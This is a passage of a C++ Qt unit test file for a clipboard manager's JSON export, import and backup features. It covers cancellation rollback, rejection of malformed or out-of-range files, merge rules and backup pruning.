    // must roll everything back, including the wipe.
    for (int i = 0; i < 300; ++i) {
        ClipboardRecord record;
        record.hash = QByteArrayLiteral("rollback-") + QByteArray::number(i);
        record.type = ContentType::Text;
        record.textData = QStringLiteral("payload %1").arg(i);
        record.preview = record.textData;
        record.timestamp = 1000 + i;
        record.sizeBytes = record.textData.size();
        record.sourceApp = QStringLiteral("seeder");
        QVERIFY(m_storage->insertOrUpdate(record) > 0);
    }
    const QString path = m_dir.filePath(QStringLiteral("rollback.json"));
    ExportImportManager::ExportRequest request;
    request.scope = ExportImportManager::Scope::Everything;
    request.path = path;
    QString error;
    QVERIFY2(m_io->exportToFile(request, &error), qPrintable(error));

    init(); // fresh database with two survivors of its own
    for (const char *name : {"survivor-1", "survivor-2"}) {
        ClipboardRecord record;
        record.hash = QByteArray(name);
        record.type = ContentType::Text;
        record.textData = QString::fromLatin1(name);
        record.preview = record.textData;
        record.timestamp = 5000;
        record.sizeBytes = record.textData.size();
        record.sourceApp = QStringLiteral("seeder");
        QVERIFY(m_storage->insertOrUpdate(record) > 0);
    }
    QSignalSpy resetSpy(m_storage, &StorageManager::storageReset);
    std::atomic<bool> cancel{false};
    const auto result = m_io->importFromFile(
        path, ExportImportManager::ImportMode::Overwrite, &cancel, [&](int done, int) {
            if (done >= 64)
                cancel.store(true, std::memory_order_relaxed);
        });
    QVERIFY(!result.ok);
    QVERIFY(result.error.contains(QStringLiteral("canceled")));
    QCOMPARE(m_storage->stats().entryCount, qint64(2)); // wipe rolled back
    // Rollback restores the database, then emits one reset so views discard
    // any cache notifications produced by shared managers in the transaction.
    QCOMPARE(resetSpy.count(), 1);
}

void TestExportImport::importReportsProgressToTotal()
{
    seed(m_storage, m_bookmarks);
    const QString path = m_dir.filePath(QStringLiteral("import-progress.json"));
    ExportImportManager::ExportRequest request;
    request.scope = ExportImportManager::Scope::Everything;
    request.path = path;
    QString error;
    QVERIFY2(m_io->exportToFile(request, &error), qPrintable(error));

    init();
    QVector<QPair<int, int>> calls;
    const auto result = m_io->importFromFile(
        path, ExportImportManager::ImportMode::Merge, nullptr,
        [&](int done, int total) { calls.append({done, total}); });
    QVERIFY2(result.ok, qPrintable(result.error));
    QVERIFY(!calls.isEmpty());
    for (int i = 1; i < calls.size(); ++i)
        QVERIFY(calls.at(i).first >= calls.at(i - 1).first);
    QCOMPARE(calls.last().first, calls.last().second);
    QCOMPARE(calls.last().second, 3);
}

void TestExportImport::klipperCancelBeforeStartImportsNothing()
{
    const QString klipperPath = m_dir.filePath(QStringLiteral("cancel-history3.sqlite"));
    const QString connectionName = QStringLiteral("klipper-cancel-fixture");
    {
        QSqlDatabase db = QSqlDatabase::addDatabase(QStringLiteral("QSQLITE"), connectionName);
        db.setDatabaseName(klipperPath);
        QVERIFY(db.open());
        QSqlQuery query(db);
        QVERIFY(query.exec(QStringLiteral(
            "CREATE TABLE main (uuid char(40) PRIMARY KEY, added_time REAL NOT NULL,"
            " last_used_time REAL, mimetypes TEXT NOT NULL, text NTEXT, starred BOOLEAN)")));
        QVERIFY(query.exec(QStringLiteral(
            "INSERT INTO main (uuid, added_time, last_used_time, mimetypes, text, starred)"
            " VALUES ('k', 1500000000.5, 1500000100.0, 'text/plain', 'klipper canceled', 0)")));
        db.close();
        db = QSqlDatabase();
        QSqlDatabase::removeDatabase(connectionName);
    }
    QSignalSpy resetSpy(m_storage, &StorageManager::storageReset);
    std::atomic<bool> cancel{true};
    const auto result = m_io->importKlipperHistory(klipperPath, &cancel, {});
    QVERIFY(!result.ok);
    QVERIFY(result.error.contains(QStringLiteral("canceled")));
    QCOMPARE(m_storage->stats().entryCount, qint64(0));
    QCOMPARE(resetSpy.count(), 0);
}

void TestExportImport::backupCancelBeforeStartWritesNothing()
{
    seed(m_storage, m_bookmarks);
    const QString folder = m_dir.filePath(QStringLiteral("backups-canceled"));
    std::atomic<bool> cancel{true};
    const auto result = m_io->writeBackup(folder, 3, &cancel, {});
    QVERIFY(!result.ok);
    QVERIFY(result.error.contains(QStringLiteral("canceled")));
    QVERIFY(ExportImportManager::listBackups(folder).isEmpty());
}

void TestExportImport::freshExportDeclaresFormatV2()
{
    seed(m_storage, m_bookmarks);

    const QString path = m_dir.filePath(QStringLiteral("tagged.json"));
    ExportImportManager::ExportRequest request;
    request.scope = ExportImportManager::Scope::Everything;
    request.path = path;
    QString error;
    QVERIFY2(m_io->exportToFile(request, &error), qPrintable(error));

    // The envelope every importer (and every old backup) relies on.
    QFile file(path);
    QVERIFY(file.open(QIODevice::ReadOnly));
    QJsonParseError parseError{};
    const QJsonDocument document = QJsonDocument::fromJson(file.readAll(), &parseError);
    QCOMPARE(parseError.error, QJsonParseError::NoError);
    QVERIFY(document.isObject());
    const QJsonObject root = document.object();
    QCOMPARE(root.value(QStringLiteral("format")).toString(),
             QStringLiteral("egoboard-export"));
    QCOMPARE(root.value(QStringLiteral("version")).toInt(), 2);
    QCOMPARE(root.value(QStringLiteral("entries")).toArray().size(), 3);
    QCOMPARE(root.value(QStringLiteral("groups")).toArray().size(), 1);
}

void TestExportImport::rejectsSchemaVariants()
{
    const auto writeFile = [this](const QString &name, const QByteArray &content) -> QString {
        const QString path = m_dir.filePath(name);
        QFile file(path);
        if (!file.open(QIODevice::WriteOnly | QIODevice::Truncate))
            return {};
        if (!content.isEmpty() && file.write(content) <= 0)
            return {};
        return path;
    };

    // Lenient: a missing/null/string/zero version reads as 0, which is not
    // newer than supported, so the file imports as an empty database.
    const QStringList lenient{
        QStringLiteral(R"({"format":"egoboard-export"})"),
        QStringLiteral(R"({"format":"egoboard-export","version":0})"),
        QStringLiteral(R"({"format":"egoboard-export","version":null})"),
        QStringLiteral(R"({"format":"egoboard-export","version":"2"})"),
        QStringLiteral(R"({"format":"egoboard-export","version":2,"entries":"oops"})"),
        QStringLiteral(R"({"format":"egoboard-export","version":2,"entries":null})"),
        QStringLiteral(R"({"format":"egoboard-export","version":2,"groups":42})"),
    };
    int counter = 0;
    for (const QString &body : lenient) {
        const QString path = writeFile(QStringLiteral("lenient-%1.json").arg(counter++),
                                       body.toUtf8());
        QVERIFY(!path.isEmpty());
        const auto result = m_io->importFromFile(path, ExportImportManager::ImportMode::Merge);
        QVERIFY2(result.ok, qPrintable(body + QStringLiteral(": ") + result.error));
        QCOMPARE(result.entriesImported, 0);
    }
    QCOMPARE(m_storage->stats().entryCount, qint64(0));

    // Strict: wrong format tag, non-object roots and unreadable bytes fail.
    const QString noFormat = writeFile(
        QStringLiteral("no-format.json"), QByteArrayLiteral(R"({"version":2})"));
    auto result = m_io->importFromFile(noFormat, ExportImportManager::ImportMode::Merge);
    QVERIFY(!result.ok);

    const QString arrayRoot = writeFile(QStringLiteral("array.json"), QByteArrayLiteral("[1,2]"));
    result = m_io->importFromFile(arrayRoot, ExportImportManager::ImportMode::Merge);
    QVERIFY(!result.ok);

    const QString empty = writeFile(QStringLiteral("empty.json"), QByteArray());
    result = m_io->importFromFile(empty, ExportImportManager::ImportMode::Merge);
    QVERIFY(!result.ok);

    const QString truncated = writeFile(QStringLiteral("truncated.json"),
                                        QByteArrayLiteral(
                                            R"({"format":"egoboard-export","version":2,"entries":[{"hash":"x")"));
    result = m_io->importFromFile(truncated, ExportImportManager::ImportMode::Merge);
    QVERIFY(!result.ok);

    result = m_io->importFromFile(m_dir.filePath(QStringLiteral("absent.json")),
                                  ExportImportManager::ImportMode::Merge);
    QVERIFY(!result.ok);
    QVERIFY(!result.error.isEmpty());

    // A directory is not a readable export.
    result = m_io->importFromFile(m_dir.path(), ExportImportManager::ImportMode::Merge);
    QVERIFY(!result.ok);
    QCOMPARE(m_storage->stats().entryCount, qint64(0));
}

void TestExportImport::unknownTypeTagFallsBackToText()
{
    const QString path = m_dir.filePath(QStringLiteral("unknown-type.json"));
    {
        QFile file(path);
        QVERIFY(file.open(QIODevice::WriteOnly | QIODevice::Truncate));
        QVERIFY(file.write(R"({"format":"egoboard-export","version":2,)"
                           R"("entries":[{"hash":"weird-type","timestamp":7,)"
                           R"("type":"hologram","text":"future payload"}]})")
                > 0);
    }
    const auto result = m_io->importFromFile(path, ExportImportManager::ImportMode::Merge);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.entriesImported, 1);

    ClipboardRecord full;
    const auto rows = m_storage->fetchAll(FilterSpec{});
    QCOMPARE(rows.size(), 1);
    QVERIFY(m_storage->fetchFull(rows.first().id, &full));
    // typeFromTag falls back to Text instead of dropping the entry.
    QCOMPARE(full.type, ContentType::Text);
    QCOMPARE(full.textData, QStringLiteral("future payload"));
}

void TestExportImport::corruptBlobAndNonNumericFields()
{
    const QString path = m_dir.filePath(QStringLiteral("non-numeric.json"));
    {
        QFile file(path);
        QVERIFY(file.open(QIODevice::WriteOnly | QIODevice::Truncate));
        QVERIFY(file.write(R"({"format":"egoboard-export","version":2,)"
                           R"("entries":[{"hash":"weird-1","timestamp":"soon",)"
                           R"("type":"text","text":"weird","sizeBytes":"big",)"
                           R"("blob":"!!!not-base64!!!"}]})")
                > 0);
    }
    // Non-numeric numbers read as 0, invalid base64 chars are skipped: the
    // import stays successful and the entry survives.
    const auto result = m_io->importFromFile(path, ExportImportManager::ImportMode::Merge);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.entriesImported, 1);
    QCOMPARE(m_storage->stats().entryCount, qint64(1));

    ClipboardRecord full;
    const auto rows = m_storage->fetchAll(FilterSpec{});
    QVERIFY(m_storage->fetchFull(rows.first().id, &full));
    QCOMPARE(full.textData, QStringLiteral("weird"));
    QVERIFY(full.hasBlob);
}

void TestExportImport::clampsOutOfRangeNumbers()
{
    // A crafted export can carry numbers beyond qint64. A direct double-to
    // integer cast is undefined there, and a negative sizeBytes would break
    // the disk-cap SUM. The import must clamp instead of crashing.
    const QString path = m_dir.filePath(QStringLiteral("out-of-range.json"));
    {
        QFile file(path);
        QVERIFY(file.open(QIODevice::WriteOnly | QIODevice::Truncate));
        QVERIFY(file.write(R"({"format":"egoboard-export","version":2,)"
                           R"("entries":[{"hash":"huge-ts","timestamp":1e308,)"
                           R"("type":"text","text":"a","sizeBytes":-1e308},)"
                           R"({"hash":"huge-size","timestamp":1,)"
                           R"("type":"text","text":"b","sizeBytes":1e308}]})")
                > 0);
    }
    const auto result = m_io->importFromFile(path, ExportImportManager::ImportMode::Merge);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.entriesImported, 2);

    const StorageStats stats = m_storage->stats();
    QCOMPARE(stats.entryCount, qint64(2));
    QVERIFY2(stats.totalBytes >= 0, qPrintable(QString::number(stats.totalBytes)));

    const auto rows = m_storage->fetchAll(FilterSpec{});
    for (const ClipboardRecord &row : rows) {
        ClipboardRecord full;
        QVERIFY(m_storage->fetchFull(row.id, &full));
        QVERIFY(full.timestamp > 0);
        QVERIFY(full.sizeBytes >= 0);
    }
}

void TestExportImport::importChargesStoredPayloadNotDeclaredSize()
{
    seed(m_storage, m_bookmarks);
    const QByteArray blob(256 * 1024, 'x');
    QVERIFY(seedImage(m_storage, QByteArrayLiteral("img-size"), blob, 2000,
                      QStringLiteral("camera")) > 0);

    const QString path = m_dir.filePath(QStringLiteral("sizes.json"));
    ExportImportManager::ExportRequest request;
    request.path = path;
    request.scope = ExportImportManager::Scope::Everything;
    QString error;
    QVERIFY(m_io->exportToFile(request, &error));

    // An older or hand-edited export may declare a stale size (or zero). The
    // stored payload is the only value stats and the disk cap can trust.
    QJsonDocument document;
    {
        QFile exported(path);
        QVERIFY(exported.open(QIODevice::ReadOnly));
        document = QJsonDocument::fromJson(exported.readAll());
    }
    QJsonObject root = document.object();
    QJsonArray entries = root.value(QStringLiteral("entries")).toArray();
    for (int i = 0; i < entries.size(); ++i) {
        QJsonObject object = entries.at(i).toObject();
        object.insert(QStringLiteral("sizeBytes"), 0.0);
        entries[i] = object;
    }
    root.insert(QStringLiteral("entries"), entries);
    document = QJsonDocument(root);
    {
        QFile file(path);
        QVERIFY(file.open(QIODevice::WriteOnly | QIODevice::Truncate));
        QVERIFY(file.write(document.toJson(QJsonDocument::Indented)) > 0);
    }

    init(); // fresh destination: every entry must be imported
    const auto result = m_io->importFromFile(path, ExportImportManager::ImportMode::Overwrite);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.entriesImported, 4);
    QCOMPARE(m_storage->stats().entryCount, qint64(4));

    qint64 expectedTotal = 0;
    for (const ClipboardRecord &row : m_storage->fetchAll(FilterSpec{})) {
        ClipboardRecord full;
        QVERIFY(m_storage->fetchFull(row.id, &full));
        const qint64 actual = full.blobData.isEmpty()
            ? full.textData.toUtf8().size()
            : qint64(full.blobData.size());
        QCOMPARE(full.sizeBytes, actual);
        expectedTotal += actual;
    }
    QCOMPARE(m_storage->stats().totalBytes, expectedTotal);

    // With honest sizes the configured cap actually prunes the oldest rows.
    QVERIFY(m_storage->enforceDiskCap(expectedTotal / 2) > 0);
    QVERIFY(m_storage->stats().totalBytes <= expectedTotal / 2);
}

void TestExportImport::overwriteRejectsEntryWithoutHashAndKeepsData()
{
    seed(m_storage, m_bookmarks);

    const QString path = m_dir.filePath(QStringLiteral("overwrite-bad-hash.json"));
    {
        QFile file(path);
        QVERIFY(file.open(QIODevice::WriteOnly | QIODevice::Truncate));
        const QString json = QStringLiteral(
            "{\"format\":\"egoboard-export\",\"version\":2,"
            "\"entries\":[{\"hash\":\"hash-0\",\"pinned\":true},"
            "{\"text\":\"this entry has no content hash\"}]}");
        QVERIFY(file.write(json.toUtf8()) > 0);
    }

    const auto result = m_io->importFromFile(path, ExportImportManager::ImportMode::Overwrite);
    QVERIFY2(!result.ok, qPrintable(result.error));
    QVERIFY(result.error.contains(QStringLiteral("hash"), Qt::CaseInsensitive));

    // The wipe must roll back with the abort: the original three rows and
    // hash-0's original flags are intact, not a one-entry restore.
    QCOMPARE(m_storage->stats().entryCount, qint64(3));
    ClipboardRecord full;
    for (const ClipboardRecord &row : m_storage->fetchAll(FilterSpec{})) {
        if (row.hash == QByteArrayLiteral("hash-0")) {
            QVERIFY(m_storage->fetchFull(row.id, &full));
            QVERIFY(!full.pinned);
            QCOMPARE(full.useCount, qint64(0));
        }
    }
}

void TestExportImport::overwritePurgesPreviousTrash()
{
    seed(m_storage, m_bookmarks);
    const auto rows = m_storage->fetchAll(FilterSpec{});
    QCOMPARE(rows.size(), qint64(3));
    const qint64 trashedId = rows.first().id;
    QCOMPARE(m_storage->softDeleteEntries({trashedId}).size(), 1);
    QCOMPARE(m_storage->trashCount(), 1);

    // The export carries live entries only, so this Overwrite must not leave
    // the pre-restore deletion recoverable in the trash.
    const QString path = m_dir.filePath(QStringLiteral("overwrite-without-trash.json"));
    ExportImportManager::ExportRequest request;
    request.path = path;
    request.scope = ExportImportManager::Scope::Everything;
    QString error;
    QVERIFY(m_io->exportToFile(request, &error));

    const auto result = m_io->importFromFile(path, ExportImportManager::ImportMode::Overwrite);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(m_storage->stats().entryCount, qint64(2)); // the two live entries
    QCOMPARE(m_storage->trashCount(), 0);

    // The old trashed id is gone, not restorable.
    QCOMPARE(m_storage->restoreTrashEntries({trashedId}), 0);
    QCOMPARE(m_storage->stats().entryCount, qint64(2));
}

void TestExportImport::v1RichExportStillImports()
{
    // A v1 file carrying the full field set plus sparse groups: blob, flags,
    // counters and non-text types must survive; the hash-less entry is
    // skipped; the child sorts before its parent; the dangling parent falls
    // back to top level.
    const QString path = m_dir.filePath(QStringLiteral("v1-rich.json"));
    {
        QFile file(path);
        QVERIFY(file.open(QIODevice::WriteOnly | QIODevice::Truncate));
        QVERIFY(file.write(R"({"format":"egoboard-export","version":1,)"
                           R"("groups":[{"id":8,"parentId":7,"name":"Child"},)"
                           R"({"id":7,"name":"Bare"},{"id":9,"parentId":999,"name":"Orphan"},)"
                           R"({"id":10,"name":"NoMeta"}],)"
                           R"("entries":[{"hash":"v1rich","timestamp":4242,)"
                           R"("type":"richtext","text":"<b>hi</b>","preview":"hi",)"
                           R"("pinned":true,"sensitive":true,"useCount":7,)"
                           R"("sourceApp":"kate","blob":"UE5HREFUQQ=="},)"
                           R"({"hash":"v1img","timestamp":100,"type":"image",)"
                           R"("blob":"UE5HREFUQQ=="},)"
                           R"({"hash":"v1files","timestamp":101,"type":"files",)"
                           R"("text":"/tmp/a.txt"},)"
                           R"({"timestamp":102,"type":"text","text":"no hash here"},)"
                           R"({"hash":"v1plain","timestamp":103,"type":"text","text":"plain"}],)"
                           R"("memberships":[{"entryHash":"v1rich","groupId":8}]})")
                > 0);
    }
    const auto result = m_io->importFromFile(path, ExportImportManager::ImportMode::Merge);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.entriesImported, 4);
    QCOMPARE(result.groupsImported, 4);
    QCOMPARE(m_storage->stats().entryCount, qint64(4));

    const auto byHash = [this](const QByteArray &hash) {
        ClipboardRecord full;
        const auto rows = m_storage->fetchAll(FilterSpec{});
        for (const ClipboardRecord &row : rows) {
            if (row.hash == hash && m_storage->fetchFull(row.id, &full))
                return full;
        }
        return ClipboardRecord{};
    };
    const ClipboardRecord rich = byHash(QByteArrayLiteral("v1rich"));
    QCOMPARE(rich.type, ContentType::RichText);
    QCOMPARE(rich.textData, QStringLiteral("<b>hi</b>"));
    QVERIFY(rich.pinned);
    QVERIFY(rich.sensitive);
    QCOMPARE(rich.useCount, 7);
    QCOMPARE(rich.sourceApp, QStringLiteral("kate"));
    QCOMPARE(rich.blobData, QByteArrayLiteral("PNGDATA"));
    QCOMPARE(byHash(QByteArrayLiteral("v1img")).type, ContentType::Image);
    QCOMPARE(byHash(QByteArrayLiteral("v1files")).type, ContentType::Files);

    const auto groups = m_bookmarks->groups();
    QCOMPARE(groups.size(), 4);
    const auto findGroup = [&groups](const QString &name) {
        for (const BookmarkGroup &group : groups) {
            if (group.name == name)
                return group;
        }
        return BookmarkGroup{};
    };
    const BookmarkGroup bare = findGroup(QStringLiteral("Bare"));
    const BookmarkGroup child = findGroup(QStringLiteral("Child"));
    const BookmarkGroup orphan = findGroup(QStringLiteral("Orphan"));
    const BookmarkGroup noMeta = findGroup(QStringLiteral("NoMeta"));
    QVERIFY(bare.id != 0 && child.id != 0 && orphan.id != 0 && noMeta.id != 0);
    QCOMPARE(bare.parentId, qint64(0));
    QCOMPARE(child.parentId, bare.id);
    QCOMPARE(orphan.parentId, qint64(0)); // dangling parentId becomes top-level
    QCOMPARE(noMeta.parentId, qint64(0));
    QCOMPARE(m_bookmarks->entryCount(child.id), 1);
}

void TestExportImport::mergeTakesMaxOfFlagsAndCounts()
{
    ClipboardRecord first;
    first.hash = QByteArrayLiteral("merge-1");
    first.type = ContentType::Text;
    first.textData = QStringLiteral("v1");
    first.preview = first.textData;
    first.timestamp = 1000;
    QVERIFY(m_storage->insertOrUpdate(first) > 0);

    ClipboardRecord second;
    second.hash = QByteArrayLiteral("merge-2");
    second.type = ContentType::Text;
    second.textData = QStringLiteral("v2");
    second.preview = second.textData;
    second.timestamp = 1000;
    const qint64 secondId = m_storage->insertOrUpdate(second);
    QVERIFY(secondId > 0);
    QVERIFY(m_storage->setOcrText(secondId, QStringLiteral("local-ocr-2")));

    // The file copy of merge-1 is older but pins/locks/raises the counters;
    // merge-2 is newer but must not clobber existing OCR text.
    const QString path = m_dir.filePath(QStringLiteral("merge-flags.json"));
    {
        QFile file(path);
        QVERIFY(file.open(QIODevice::WriteOnly | QIODevice::Truncate));
        QVERIFY(file.write(R"({"format":"egoboard-export","version":2,)"
                           R"("entries":[{"hash":"merge-1","timestamp":500,)"
                           R"("type":"text","text":"v1-file","pinned":true,)"
                           R"("sensitive":true,"useCount":9,"ocrText":"file-ocr",)"
                           R"("tags":["b","a"]},)"
                           R"({"hash":"merge-2","timestamp":2000,)"
                           R"("type":"text","text":"v2-file","useCount":3,)"
                           R"("ocrText":"file-ocr-2"}]})")
                > 0);
    }
    const auto result = m_io->importFromFile(path, ExportImportManager::ImportMode::Merge);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.entriesMerged, 2);
    QCOMPARE(result.tagsImported, 2); // tag union applies on the merge path too

    const auto byHash = [this](const QByteArray &hash) {
        ClipboardRecord full;
        const auto rows = m_storage->fetchAll(FilterSpec{});
        for (const ClipboardRecord &row : rows) {
            if (row.hash == hash && m_storage->fetchFull(row.id, &full))
                return full;
        }
        return ClipboardRecord{};
    };
    const ClipboardRecord merged = byHash(QByteArrayLiteral("merge-1"));
    QCOMPARE(merged.timestamp, qint64(1000)); // newer local copy wins
    QVERIFY(merged.pinned); // MAX(pinned): the file locks it
    QVERIFY(merged.sensitive); // MAX(sensitive): the file locks it
    QCOMPARE(merged.useCount, 9); // MAX(use_count)
    QCOMPARE(merged.ocrText, QStringLiteral("file-ocr")); // fill-if-empty
    QCOMPARE(merged.textData, QStringLiteral("v1")); // payload is never rewritten
    const QStringList tags{QStringLiteral("a"), QStringLiteral("b")};
    const auto rows = m_storage->fetchAll(FilterSpec{});
    qint64 mergedId = 0;
    for (const ClipboardRecord &row : rows) {
        if (row.hash == QByteArrayLiteral("merge-1"))
            mergedId = row.id;
    }
    QVERIFY(mergedId != 0);
    QCOMPARE(m_storage->tagsForEntry(mergedId), tags);

    const ClipboardRecord kept = byHash(QByteArrayLiteral("merge-2"));
    QCOMPARE(kept.timestamp, qint64(2000));
    QCOMPARE(kept.ocrText, QStringLiteral("local-ocr-2")); // existing OCR wins
}

void TestExportImport::duplicateSnippetNameLeftUntouched()
{
    QVERIFY(m_snippets->createSnippet(QStringLiteral("Signature"),
                                      QStringLiteral("local template"))
            > 0);
    const QString path = m_dir.filePath(QStringLiteral("dup-snippets.json"));
    {
        QFile file(path);
        QVERIFY(file.open(QIODevice::WriteOnly | QIODevice::Truncate));
        QVERIFY(file.write(R"({"format":"egoboard-export","version":2,)"
                           R"("snippets":[{"name":"Signature","template":"imported template"},)"
                           R"({"name":"  Signature  ","template":"whitespace twin"},)"
                           R"({"name":"Fresh","template":"fresh template"}]})")
                > 0);
    }
    const auto result = m_io->importFromFile(path, ExportImportManager::ImportMode::Merge);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.snippetsImported, 1);

    // The name is the identity: the local snippet keeps its template.
    const auto snippets = m_snippets->snippets();
    QCOMPARE(snippets.size(), 2);
    for (const Snippet &snippet : snippets) {
        if (snippet.name == QStringLiteral("Signature"))
            QCOMPARE(snippet.templateText, QStringLiteral("local template"));
        else
            QCOMPARE(snippet.name, QStringLiteral("Fresh"));
    }
}

void TestExportImport::intraFileDuplicatesSkippedInOverwrite()
{
    const QString path = m_dir.filePath(QStringLiteral("intra-dup.json"));
    {
        QFile file(path);
        QVERIFY(file.open(QIODevice::WriteOnly | QIODevice::Truncate));
        QVERIFY(file.write(R"({"format":"egoboard-export","version":2,)"
                           R"("entries":[{"hash":"dup","timestamp":1,)"
                           R"("type":"text","text":"first"},)"
                           R"({"hash":"dup","timestamp":2,)"
                           R"("type":"text","text":"second"}]})")
                > 0);
    }
    // Overwrite wiped first, so the second same-hash row is a duplicate
    // inside the file — not a merge.
    const auto result = m_io->importFromFile(path, ExportImportManager::ImportMode::Overwrite);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.entriesImported, 1);
    QCOMPARE(result.entriesSkipped, 1);
    QCOMPARE(m_storage->stats().entryCount, qint64(1));
}

void TestExportImport::danglingMembershipsIgnored()
{
    const qint64 group = m_bookmarks->createGroup(QStringLiteral("G"));
    QVERIFY(group != 0);
    const QString path = m_dir.filePath(QStringLiteral("dangling.json"));
    {
        QFile file(path);
        QVERIFY(file.open(QIODevice::WriteOnly | QIODevice::Truncate));
        QVERIFY(file.write(R"({"format":"egoboard-export","version":2,)"
                           R"("groups":[{"id":5,"name":"G"}],)"
                           R"("entries":[{"hash":"real","timestamp":1,)"
                           R"("type":"text","text":"real"}],)"
                           R"("memberships":[{"entryHash":"ghost","groupId":5},)"
                           R"({"entryHash":"real","groupId":77}]})")
                > 0);
    }
    const auto result = m_io->importFromFile(path, ExportImportManager::ImportMode::Merge);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.entriesImported, 1);
    QCOMPARE(m_storage->stats().entryCount, qint64(1));

    qint64 localGroup = 0;
    for (const BookmarkGroup &candidate : m_bookmarks->groups()) {
        if (candidate.name == QStringLiteral("G"))
            localGroup = candidate.id;
    }
    QVERIFY(localGroup != 0);
    QCOMPARE(m_bookmarks->entryCount(localGroup), 0); // unknown hash ignored
}

void TestExportImport::badSavedSearchFilterStillImports()
{
    const QString path = m_dir.filePath(QStringLiteral("bad-filter.json"));
    {
        QFile file(path);
        QVERIFY(file.open(QIODevice::WriteOnly | QIODevice::Truncate));
        QVERIFY(file.write(R"({"format":"egoboard-export","version":2,)"
                           R"("savedSearches":[{"name":"Broken","filter":"oops"},)"
                           R"({"name":"","filter":{}}]})")
                > 0);
    }
    // A non-object filter degrades to the default FilterSpec; the empty name
    // is skipped.
    const auto result = m_io->importFromFile(path, ExportImportManager::ImportMode::Merge);
    QVERIFY2(result.ok, qPrintable(result.error));
    QCOMPARE(result.savedSearchesImported, 1);
    const auto searches = m_storage->savedSearches();
    QCOMPARE(searches.size(), 1);
    QCOMPARE(searches.first().name, QStringLiteral("Broken"));
}

void TestExportImport::staticHelpersReportKnownIds()
{
    QCOMPARE(ExportImportManager::formatId(ExportImportManager::ExportFormat::Json),
             QStringLiteral("json"));
    QCOMPARE(ExportImportManager::formatId(ExportImportManager::ExportFormat::Markdown),
             QStringLiteral("markdown"));
    QCOMPARE(ExportImportManager::formatId(ExportImportManager::ExportFormat::Csv),
             QStringLiteral("csv"));
    QCOMPARE(ExportImportManager::formatId(ExportImportManager::ExportFormat::Html),
             QStringLiteral("html"));
    QCOMPARE(ExportImportManager::exportFormatTag(), QStringLiteral("egoboard-export"));
    QCOMPARE(ExportImportManager::exportFormatVersion(), 2);
    QCOMPARE(ExportImportManager::imageExportFormatTag(),
             QStringLiteral("egoboard-image-export"));
    QCOMPARE(ExportImportManager::imageExportFormatVersion(), 1);
    QCOMPARE(ExportImportManager::ImageExportRequest::imageFileFormatName(
                 ExportImportManager::ImageExportRequest::ImageFileFormat::Png),
             QStringLiteral("png"));
    QCOMPARE(ExportImportManager::ImageExportRequest::imageFileFormatName(
                 ExportImportManager::ImageExportRequest::ImageFileFormat::Jpeg),
             QStringLiteral("jpeg"));
    QVERIFY(ExportImportManager::defaultKlipperPath().endsWith(
        QStringLiteral("/klipper/history3.sqlite")));
}

void TestExportImport::backupPruningEdgeCases()
{
    seed(m_storage, m_bookmarks);
    const QString folder = m_dir.filePath(QStringLiteral("backups-prune"));

    // keep=1 prunes inside the call itself, even for same-millisecond runs
    // (the -001/-002 sequence keeps name order chronological).
    QList<int> pruned;
    for (int i = 0; i < 3; ++i) {
        const auto result = m_io->writeBackup(folder, 1);
        QVERIFY2(result.ok, qPrintable(result.error));
        pruned.append(result.pruned);
    }
    const QList<int> expected{0, 1, 1};
    QCOMPARE(pruned, expected);
    QCOMPARE(ExportImportManager::listBackups(folder).size(), 1);

    // keep<=0 keeps everything; keep above the count removes nothing.
    QCOMPARE(ExportImportManager::pruneBackups(folder, 0), 0);
    QCOMPARE(ExportImportManager::pruneBackups(folder, -5), 0);
    QCOMPARE(ExportImportManager::pruneBackups(folder, 99), 0);
    QCOMPARE(ExportImportManager::listBackups(folder).size(), 1);

    QVERIFY(ExportImportManager::listBackups(m_dir.filePath(QStringLiteral("absent"))).isEmpty());
}

void TestExportImport::backupListingIncludesZipAndBundleDirectories()
{
    const QString folder = m_dir.filePath(QStringLiteral("backup-formats"));
    QVERIFY(QDir().mkpath(folder));
    const QString legacy = QDir(folder).filePath(
        QStringLiteral("egoboard-backup-20200101-000000-001.json"));
    const QString zip = QDir(folder).filePath(
        QStringLiteral("egoboard-backup-20200102-000000-001.zip"));
    const QString bundle = QDir(folder).filePath(
        QStringLiteral("egoboard-backup-20200103-000000-001.backup"));
    for (const QString &path : {legacy, zip}) {
        QFile file(path);
        QVERIFY(file.open(QIODevice::WriteOnly));
        QCOMPARE(file.write(QByteArrayLiteral("fixture")), qint64(7));
    }
    QVERIFY(QDir().mkpath(bundle));
    QFile bundlePayload(QDir(bundle).filePath(QStringLiteral("history.json")));
    QVERIFY(bundlePayload.open(QIODevice::WriteOnly));
    QCOMPARE(bundlePayload.write(QByteArrayLiteral("fixture")), qint64(7));
    bundlePayload.close();

    const QStringList newestFirst = ExportImportManager::listBackups(folder);
    QCOMPARE(newestFirst.size(), 3);
    QCOMPARE(newestFirst.first(), bundle);
    QCOMPARE(ExportImportManager::pruneBackups(folder, 1), 2);
    QCOMPARE(ExportImportManager::listBackups(folder), QStringList{bundle});
    QVERIFY(QFileInfo::exists(bundlePayload.fileName()));
}

void TestExportImport::exportPathEdgeCases()
{
    seed(m_storage, m_bookmarks);

    ExportImportManager::ExportRequest empty;
    empty.scope = ExportImportManager::Scope::Everything;
    empty.path = QString();
    QString error;
    QVERIFY(!m_io->exportToFile(empty, &error));
    QVERIFY(!error.isEmpty());

    // A directory is not a writable export target.
    ExportImportManager::ExportRequest directory = empty;
    directory.path = m_dir.path();
    error.clear();
    QVERIFY(!m_io->exportToFile(directory, &error));
    QVERIFY(!error.isEmpty());

    // Reading formats honor mid-run cancel the same way JSON does: no file.
    for (int i = 0; i < 300; ++i) {
        ClipboardRecord record;
        record.hash = QByteArrayLiteral("csv-cancel-") + QByteArray::number(i);
        record.type = ContentType::Text;
        record.textData = QStringLiteral("payload %1").arg(i);
        record.preview = record.textData;
        record.timestamp = 1000 + i;
        record.sizeBytes = record.textData.size();
        record.sourceApp = QStringLiteral("seeder");
